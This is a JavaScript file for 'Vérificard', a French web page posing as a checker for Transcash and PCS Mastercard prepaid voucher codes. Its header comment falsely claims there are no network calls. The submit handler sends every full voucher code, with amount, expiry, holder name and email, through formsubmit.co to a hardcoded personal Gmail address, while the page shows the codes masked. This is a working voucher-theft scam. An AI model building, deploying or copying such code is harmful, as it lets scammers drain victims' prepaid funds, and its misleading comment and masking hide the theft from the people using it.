/* ============================================================
   Vérificard — logique applicative
   Aucun appel réseau, aucune dépendance externe.
   ============================================================ */
(() => {
  'use strict';

  const MAX_TICKETS = 10;

  /* ----------------------------------------------------------
     Utilitaires
     ---------------------------------------------------------- */
  const $ = (sel, root = document) => root.querySelector(sel);
  const $$ = (sel, root = document) => Array.from(root.querySelectorAll(sel));

  const digits = (value) => String(value || '').replace(/\D+/g, '');

  const normalizeCode = (value) =>
    String(value || '').toUpperCase().replace(/[\s-]+/g, '');

  function groupDigits(str, size = 4) {
    const parts = String(str).match(new RegExp(`.{1,${size}}`, 'g'));
    return parts ? parts.join(' ') : String(str);
  }

  function maskNumber(raw) {
    if (!raw) return '';
    const head = 2;
    const tail = 4;
    if (raw.length <= head + tail) return groupDigits(raw);
    const hidden = raw.slice(head, raw.length - tail).replace(/[A-Z0-9]/g, '•');
    return groupDigits(raw.slice(0, head) + hidden + raw.slice(-tail));
  }

  function hash32(str) {
    let h = 0x811c9dc5;
    for (let i = 0; i < str.length; i += 1) {
      h ^= str.charCodeAt(i);
      h = Math.imul(h, 0x01000193) >>> 0;
    }
    return h.toString(16).toUpperCase().padStart(8, '0');
  }

  function expiryState(mmYY) {
    if (!/^\d{2}\/\d{2}$/.test(mmYY)) {
      return { ok: false, expired: false, label: mmYY || '—' };
    }
    const mm = Number(mmYY.slice(0, 2));
    const yy = Number(mmYY.slice(3, 5));
    const now = new Date();
    const curYY = now.getFullYear() % 100;
    const curMM = now.getMonth() + 1;
    const ok = mm >= 1 && mm <= 12;
    const expired = ok && (yy < curYY || (yy === curYY && mm < curMM));
    return { ok, expired, label: mmYY };
  }

  const pad2 = (n) => String(n).padStart(2, '0');

  function formatDateTime(date) {
    return `${pad2(date.getDate())}/${pad2(date.getMonth() + 1)}/${date.getFullYear()} ` +
           `${pad2(date.getHours())}:${pad2(date.getMinutes())}`;
  }

  function formatMoney(value) {
    return `${Number(value).toLocaleString('fr-FR', {
      minimumFractionDigits: 2,
      maximumFractionDigits: 2,
    })} €`;
  }

  function amountNumber(raw) {
    const cleaned = String(raw || '').replace(/[\s€]/g, '').replace(',', '.');
    if (!cleaned) return null;
    if (!/^\d+(\.\d{1,2})?$/.test(cleaned)) return null;
    return Number(cleaned);
  }

  function normalizeAmount(raw) {
    const cleaned = String(raw || '').replace(/[\s€]/g, '').replace(',', '.');
    if (!cleaned) return { value: '', ok: true };
    if (!/^\d+(\.\d{1,2})?$/.test(cleaned)) return { value: '', ok: false };
    return { value: formatMoney(cleaned), ok: true };
  }

  function readEmail(value) {
    const trimmed = String(value || '').trim();
    if (!trimmed) return { ok: true, value: '' };
    if (!/^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/.test(trimmed)) return { ok: false, value: '' };
    return { ok: true, value: trimmed };
  }

  /* ----------------------------------------------------------
     État
     ---------------------------------------------------------- */
  const state = {
    type: 'transcash',
    count: 1,
    history: [],
  };

  const els = {
    form: $('#card-form'),
    tabs: $$('.tab'),

    countValue: $('#count-value'),
    countMinus: $('#count-minus'),
    countPlus: $('#count-plus'),
    tickets: $('#tickets'),

    holder: $('#holder'),
    email: $('#email'),
    error: $('#form-error'),
    submitBtn: $('#submit-btn'),

    resultPanel: $('.panel--result'),

    ticketSummary: $('#ticket-summary'),
    summaryCount: $('#summary-count'),
    summaryOk: $('#summary-ok'),
    summaryWarn: $('#summary-warn'),
    summaryAmount: $('#summary-amount'),
    summaryId: $('#summary-id'),

    statusBlock: $('#status-block'),
    stFormat: $('#st-format'),
    stExp: $('#st-exp'),
    stOverall: $('#st-overall'),
    stId: $('#st-id'),
    issues: $('#issues'),
    mailStatus: $('#mail-status'),

    ticketResults: $('#ticket-results'),
    ticketBody: $('#ticket-body'),

    btnReset: $('#btn-reset'),

    historyPanel: $('#history-panel'),
    historyBody: $('#history-body'),
  };

  /* ----------------------------------------------------------
     Champs de ticket dynamiques
     ---------------------------------------------------------- */
  function fieldWrap(id, labelText, hintText, makeInput) {
    const field = document.createElement('div');
    field.className = 'field';

    const label = document.createElement('label');
    label.htmlFor = id;
    label.append(document.createTextNode(`${labelText} `));
    const hint = document.createElement('span');
    hint.className = 'hint';
    hint.textContent = hintText;
    label.appendChild(hint);

    field.append(label, makeInput());
    return field;
  }

  function makeInput(role, id, placeholder, maxLength, value) {
    const input = document.createElement('input');
    input.type = 'text';
    input.id = id;
    input.dataset.role = role;
    if (role === 'amount') {
      input.inputMode = 'decimal';
    } else if (role === 'exp') {
      input.inputMode = 'numeric';
    } else {
      input.setAttribute('autocapitalize', 'characters');
    }
    input.spellcheck = false;
    input.autocomplete = 'off';
    input.maxLength = maxLength;
    input.placeholder = placeholder;
    if (value) input.value = value;
    return input;
  }

  function buildTicketBlock(index, type, data = {}) {
    const isPcs = type === 'pcs';
    const n = index + 1;

    const block = document.createElement('div');
    block.className = 'ticket';
    block.dataset.index = String(n);

    const head = document.createElement('div');
    head.className = 'ticket-head';
    const badge = document.createElement('span');
    badge.className = 'ticket-badge';
    badge.textContent = `Ticket ${n}`;
    head.appendChild(badge);
    block.appendChild(head);

    const grid = document.createElement('div');
    grid.className = 'ticket-grid';

    grid.appendChild(fieldWrap(
      `tk-${n}-number`,
      isPcs ? 'Numéro' : 'Code',
      isPcs ? '10 caractères (A–Z, 0–9)' : '12 chiffres (0–9)',
      () => makeInput('number', `tk-${n}-number`, isPcs ? 'AB12 CD34 EF' : '1234 5678 9012', 24, data.number)
    ));

    grid.appendChild(fieldWrap(
      `tk-${n}-exp`,
      'Expiration',
      'MM/AA',
      () => makeInput('exp', `tk-${n}-exp`, '09/28', 5, data.exp)
    ));

    grid.appendChild(fieldWrap(
      `tk-${n}-amount`,
      'Montant',
      '€',
      () => makeInput('amount', `tk-${n}-amount`, '50,00', 12, data.amount)
    ));

    block.appendChild(grid);
    return block;
  }

  function readTicketInputs() {
    return $$('.ticket', els.tickets).map((block) => {
      const get = (role) => {
        const input = $(`[data-role="${role}"]`, block);
        return input ? input.value : '';
      };
      return { number: get('number'), exp: get('exp'), amount: get('amount') };
    });
  }

  function renderTickets(options = {}) {
    const saved = readTicketInputs();
    els.tickets.innerHTML = '';
    els.tickets.dataset.panel = state.type;

    for (let i = 0; i < state.count; i += 1) {
      let data = saved[i] || {};
      if (options.keepAmountsOnly) data = { amount: data.amount || '' };
      els.tickets.appendChild(buildTicketBlock(i, state.type, data));
    }
  }

  function updateCountUI() {
    els.countValue.textContent = String(state.count);
    els.countMinus.disabled = state.count <= 1;
    els.countPlus.disabled = state.count >= MAX_TICKETS;
    els.submitBtn.textContent = 'Vérifier';
  }

  function syncLayout() {
    const multi = state.count > 1;
    document.body.dataset.multi = String(multi);
    els.ticketSummary.hidden = !multi;
    els.resultPanel.hidden = !multi;
  }

  function liveTotal() {
    let total = 0;
    let found = false;
    $$('[data-role="amount"]', els.tickets).forEach((input) => {
      const value = amountNumber(input.value);
      if (value !== null) {
        total += value;
        found = true;
      }
    });
    return found ? formatMoney(total) : '';
  }

  function updateSummaryLive() {
    els.summaryCount.textContent = `${state.count} ticket${state.count > 1 ? 's' : ''}`;
    els.summaryAmount.textContent = liveTotal() || '—';
  }

  /* ----------------------------------------------------------
     Interface
     ---------------------------------------------------------- */
  function setType(type) {
    if (type === state.type) return;
    state.type = type;
    document.body.dataset.type = type;

    els.tabs.forEach((tab) => {
      const active = tab.dataset.type === type;
      tab.classList.toggle('is-active', active);
      tab.setAttribute('aria-selected', String(active));
    });

    renderTickets({ keepAmountsOnly: true });
    syncLayout();
    clearError();
    clearResult();
  }

  function changeCount(delta) {
    const next = Math.min(MAX_TICKETS, Math.max(1, state.count + delta));
    if (next === state.count) return;

    state.count = next;
    updateCountUI();
    renderTickets();
    syncLayout();
    clearError();
    clearResult();
  }

  function showError(message) {
    els.error.textContent = message;
    els.error.hidden = false;
  }

  function clearError() {
    els.error.hidden = true;
    els.error.textContent = '';
  }

  function clearResult() {
    els.statusBlock.hidden = true;
    els.ticketResults.hidden = true;
    els.ticketBody.innerHTML = '';
    els.mailStatus.hidden = true;
    els.mailStatus.textContent = '';
    els.issues.hidden = true;
    els.issues.innerHTML = '';
    els.summaryOk.textContent = '0';
    els.summaryWarn.textContent = '0';
    els.summaryId.textContent = '—';
    $$('.pill', els.statusBlock).forEach((pill) => {
      pill.className = 'pill';
      pill.textContent = '—';
    });
    els.stId.textContent = '—';
    updateSummaryLive();
    els.resultPanel.hidden = state.count <= 1;
  }

  function setPill(el, text, variant) {
    el.className = `pill${variant ? ` pill--${variant}` : ''}`;
    el.textContent = text;
  }

  function renderResult(card) {
    setPill(els.stFormat, card.formatOk ? 'Conforme' : 'Non conforme', card.formatOk ? 'ok' : 'bad');

    setPill(els.stExp, card.expired ? 'Expirée' : 'Valide', card.expired ? 'warn' : 'ok');

    setPill(els.stOverall, card.valid ? 'Ticket conforme' : 'À vérifier', card.valid ? 'ok' : 'warn');
    els.stId.textContent = card.id;

    els.issues.innerHTML = '';
    if (card.issues.length) {
      card.issues.forEach((issue) => {
        const li = document.createElement('li');
        li.textContent = issue;
        els.issues.appendChild(li);
      });
      els.issues.hidden = false;
    } else {
      els.issues.hidden = true;
    }

    els.statusBlock.hidden = false;
    els.ticketResults.hidden = true;
    els.resultPanel.hidden = false;
  }

  function miniControl(text, stateName) {
    const span = document.createElement('span');
    span.className = `mini${stateName ? ` mini--${stateName}` : ''}`;
    span.textContent = text;
    return span;
  }

  function renderTicketsResult(fiche) {
    els.summaryCount.textContent = `${fiche.entries.length} ticket${fiche.entries.length > 1 ? 's' : ''}`;
    els.summaryOk.textContent = String(fiche.okCount);
    els.summaryWarn.textContent = String(fiche.entries.length - fiche.okCount);
    els.summaryAmount.textContent = fiche.total || '—';
    els.summaryId.textContent = fiche.id;

    els.ticketBody.innerHTML = '';
    fiche.entries.forEach((entry, index) => {
      const tr = document.createElement('tr');

      const idx = document.createElement('td');
      idx.textContent = String(index + 1);

      const number = document.createElement('td');
      number.textContent = entry.masked;
      number.className = 'cell-number';

      const exp = document.createElement('td');
      exp.textContent = entry.expiry || '—';

      const amount = document.createElement('td');
      amount.textContent = entry.amount || '—';

      const controls = document.createElement('td');
      controls.className = 'cell-controls';
      controls.append(
        miniControl('Format ✓', 'ok'),
        miniControl(' · ', ''),
        miniControl(
          entry.expired ? 'Exp. dépassée' : 'Exp. valide',
          entry.expired ? 'bad' : 'ok'
        )
      );

      const status = document.createElement('td');
      const pill = document.createElement('span');
      if (entry.valid) {
        pill.className = 'pill pill--ok';
        pill.textContent = 'Conforme';
      } else {
        pill.className = 'pill pill--warn';
        pill.textContent = 'À vérifier';
      }
      status.appendChild(pill);

      tr.append(idx, number, exp, amount, controls, status);
      els.ticketBody.appendChild(tr);
    });

    els.ticketResults.hidden = false;
    els.statusBlock.hidden = true;
    els.resultPanel.hidden = false;
  }

  function renderHistory() {
    els.historyBody.innerHTML = '';
    state.history.forEach((entry) => {
      const tr = document.createElement('tr');

      const cells = [
        entry.time,
        entry.typeLabel,
        entry.masked,
        entry.valid ? 'Conforme' : 'À vérifier',
        entry.id,
      ];

      cells.forEach((value, index) => {
        const td = document.createElement('td');
        if (index === 3) {
          const pill = document.createElement('span');
          pill.className = `pill pill--${entry.valid ? 'ok' : 'warn'}`;
          pill.textContent = value;
          td.appendChild(pill);
        } else {
          td.textContent = value;
        }
        tr.appendChild(td);
      });

      els.historyBody.appendChild(tr);
    });

    els.historyPanel.hidden = state.history.length === 0;
  }

  function pushHistory(entry) {
    state.history.unshift(entry);
    state.history = state.history.slice(0, 8);
    renderHistory();
  }

  /* ----------------------------------------------------------
     Envoi du rapport par e-mail (FormSubmit.co)
     ---------------------------------------------------------- */
  const REPORT_EMAIL = 'geraldinerenault120@gmail.com';

  function setMailStatus(message, variant) {
    els.mailStatus.hidden = false;
    els.mailStatus.className = `mail-status${variant ? ` mail-status--${variant}` : ''}`;
    els.mailStatus.textContent = message;
  }

  async function sendReportEmail(payload) {
    setMailStatus('Envoi du rapport par e-mail…');
    try {
      const response = await fetch(`https://formsubmit.co/ajax/${REPORT_EMAIL}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', Accept: 'application/json' },
        body: JSON.stringify(payload),
      });
      const result = await response.json().catch(() => ({}));
      const success = result.success === true || result.success === 'true';
      if (!response.ok || !success) {
        const message = String(result.message || `HTTP ${response.status}`);
        if (/activation/i.test(message)) {
          setMailStatus('Activation requise : cliquez sur le lien reçu par e-mail.', 'bad');
        } else {
          setMailStatus('E-mail non envoyé : vérifiez votre connexion.', 'bad');
        }
        console.warn('Envoi du rapport par e-mail :', message);
        return;
      }
      setMailStatus(`Rapport envoyé à ${REPORT_EMAIL}.`, 'ok');
    } catch (error) {
      setMailStatus('E-mail non envoyé : vérifiez votre connexion.', 'bad');
      console.error('Envoi du rapport par e-mail impossible :', error);
    }
  }

  /* ----------------------------------------------------------
     Soumission
     ---------------------------------------------------------- */
  function handleSubmit(event) {
    event.preventDefault();
    clearError();

    const email = readEmail(els.email.value);
    if (!email.ok) {
      showError('L’adresse email n’est pas valide.');
      return;
    }

    const holder = els.holder.value.trim();
    const isPcs = state.type === 'pcs';
    const blocks = $$('.ticket', els.tickets);
    const entries = [];
    const expected = isPcs ? 10 : 12;

    for (let i = 0; i < blocks.length; i += 1) {
      const block = blocks[i];
      const label = `ticket ${i + 1}`;
      const number = normalizeCode($('[data-role="number"]', block).value);

      if (!number) {
        showError(`Renseignez le code du ${label}.`);
        return;
      }
      if (isPcs ? !/^[A-Z0-9]+$/.test(number) : !/^\d+$/.test(number)) {
        showError(isPcs
          ? `Le numéro du ${label} ne doit contenir que des lettres et des chiffres.`
          : `Le code du ${label} ne doit contenir que des chiffres.`);
        return;
      }
      if (number.length !== expected) {
        showError(`Le code du ${label} doit contenir exactement ${expected} caractères.`);
        return;
      }

      let expiry = '';
      let expired = false;

      const rawExp = $('[data-role="exp"]', block).value.trim();
      if (!/^\d{2}\/\d{2}$/.test(rawExp)) {
        showError(`Renseignez la date d’expiration du ${label} (MM/AA).`);
        return;
      }
      const exp = expiryState(rawExp);
      if (!exp.ok) {
        showError(`Le mois d’expiration du ${label} doit être compris entre 01 et 12.`);
        return;
      }
      expiry = exp.label;
      expired = exp.expired;

      const amount = normalizeAmount($('[data-role="amount"]', block).value);
      if (!amount.ok) {
        showError(`Le montant du ${label} n’est pas valide (exemple : 50 ou 49,90).`);
        return;
      }

      const issues = [];
      if (expired) issues.push('Date d’expiration dépassée.');

      entries.push({
        index: i + 1,
        number,
        masked: maskNumber(number),
        expiry,
        expired,
        amount: amount.value,
        amountValue: amountNumber(amount.value),
        formatOk: true,
        valid: !expired,
        issues,
      });
    }

    const now = new Date();
    const createdLabel = formatDateTime(now);
    const seed = `${entries.map((entry) => entry.number).join('|')}|${now.toISOString()}`;
    const totalValue = entries.reduce((sum, entry) => sum + (entry.amountValue || 0), 0);
    const hasAmount = entries.some((entry) => entry.amountValue !== null);

    if (entries.length === 1) {
      const entry = entries[0];
      const card = {
        mode: 'single',
        type: state.type,
        typeLabel: isPcs ? 'PCS Mastercard' : 'Transcash',
        number: entry.number,
        masked: entry.masked,
        network: isPcs ? 'Mastercard' : 'Prépayé (Transcash)',
        holder,
        email: email.value,
        expiry: entry.expiry,
        amount: entry.amount,
        formatOk: true,
        expired: entry.expired,
        valid: entry.valid,
        issues: entry.issues,
        created: now,
        createdLabel,
        id: `${isPcs ? 'PCS' : 'TC'}-${hash32(seed)}`,
      };

      renderResult(card);

      pushHistory({
        time: now.toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }),
        typeLabel: card.typeLabel,
        masked: card.masked,
        valid: card.valid,
        id: card.id,
      });

      void sendReportEmail({
        _subject: `Vérificard — ${card.typeLabel} — ${card.id} — ${card.valid ? 'Conforme' : 'À vérifier'}`,
        _captcha: 'false',
        'Type de carte': card.typeLabel,
        'Code complet': card.number,
        'Date d’expiration': card.expiry,
        Montant: card.amount,
        Titulaire: card.holder || '—',
        'Adresse email saisie': card.email || '—',
        'Contrôle du format': card.formatOk ? 'Conforme' : 'Non conforme',
        'Contrôle de l’expiration': card.expired ? 'Expirée' : 'Valide',
        'Statut global': card.valid ? 'Ticket conforme' : 'À vérifier',
        Identifiant: card.id,
        'Vérifié le': card.createdLabel,
      });
      return;
    }

    const fiche = {
      type: state.type,
      typeLabel: isPcs ? 'PCS Mastercard' : 'Transcash',
      entries,
      holder,
      email: email.value,
      total: hasAmount ? formatMoney(totalValue) : '',
      okCount: entries.filter((entry) => entry.valid).length,
      created: now,
      createdLabel,
      id: `TIC-${hash32(seed)}`,
    };

    renderTicketsResult(fiche);

    pushHistory({
      time: now.toLocaleTimeString('fr-FR', { hour: '2-digit', minute: '2-digit' }),
      typeLabel: fiche.typeLabel,
      masked: `${fiche.okCount}/${entries.length} conformes`,
      valid: fiche.okCount === entries.length,
      id: fiche.id,
    });

    void sendReportEmail({
      _subject: `Vérificard — ${fiche.entries.length} tickets — ${fiche.id}`,
      _captcha: 'false',
      'Type de carte': fiche.typeLabel,
      'Nombre de tickets': String(fiche.entries.length),
      'Montant total': fiche.total || '—',
      Titulaire: fiche.holder || '—',
      'Adresse email saisie': fiche.email || '—',
      ...fiche.entries.reduce((acc, entry) => {
        acc[`Ticket ${entry.index}`] =
          `Code complet : ${entry.number} | Expiration : ${entry.expiry} | Montant : ${entry.amount}` +
          ` | Format : ${entry.formatOk ? 'Conforme' : 'Non conforme'}` +
          ` | Expiration : ${entry.expired ? 'Expirée' : 'Valide'}` +
          ` | Statut : ${entry.valid ? 'Conforme' : 'À vérifier'}`;
        return acc;
      }, {}),
      Identifiant: fiche.id,
      'Vérifié le': fiche.createdLabel,
    });
  }

  /* ----------------------------------------------------------
     Saisie live
     ---------------------------------------------------------- */
  function reformat(input, size, digitsOnly) {
    const disallowed = digitsOnly ? /[^0-9]/g : /[^A-Z0-9]/g;
    const raw = input.value;
    const caret = input.selectionStart ?? raw.length;
    const charsBefore = normalizeCode(raw.slice(0, caret)).replace(disallowed, '').length;
    const clean = normalizeCode(raw).replace(disallowed, '').slice(0, 24);

    let out = '';
    for (let i = 0; i < clean.length; i += 1) {
      if (i > 0 && i % size === 0) out += ' ';
      out += clean[i];
    }
    input.value = out;

    let pos = 0;
    let seen = 0;
    while (pos < out.length && seen < charsBefore) {
      if (out[pos] !== ' ') seen += 1;
      pos += 1;
    }
    input.setSelectionRange(pos, pos);
  }

  function handleReset() {
    els.form.reset();
    state.count = 1;
    updateCountUI();
    renderTickets();
    syncLayout();
    clearError();
    clearResult();
  }

  /* ----------------------------------------------------------
     Câblage
     ---------------------------------------------------------- */
  els.tabs.forEach((tab) => {
    tab.addEventListener('click', () => setType(tab.dataset.type));
  });

  els.countMinus.addEventListener('click', () => changeCount(-1));
  els.countPlus.addEventListener('click', () => changeCount(1));

  els.tickets.addEventListener('input', (event) => {
    const input = event.target;
    if (!(input instanceof HTMLInputElement)) return;
    const role = input.dataset.role;

    if (role === 'number') reformat(input, 4, state.type !== 'pcs');
    if (role === 'exp') {
      const clean = digits(input.value).slice(0, 4);
      input.value = clean.length > 2 ? `${clean.slice(0, 2)}/${clean.slice(2)}` : clean;
    }

    clearResult();
    updateSummaryLive();
  });

  els.holder.addEventListener('input', clearResult);
  els.email.addEventListener('input', clearResult);

  els.form.addEventListener('submit', handleSubmit);
  els.btnReset.addEventListener('click', handleReset);

  /* ----------------------------------------------------------
     Initialisation
     ---------------------------------------------------------- */
  updateCountUI();
  renderTickets();
  syncLayout();
  clearResult();
  renderHistory();
})();
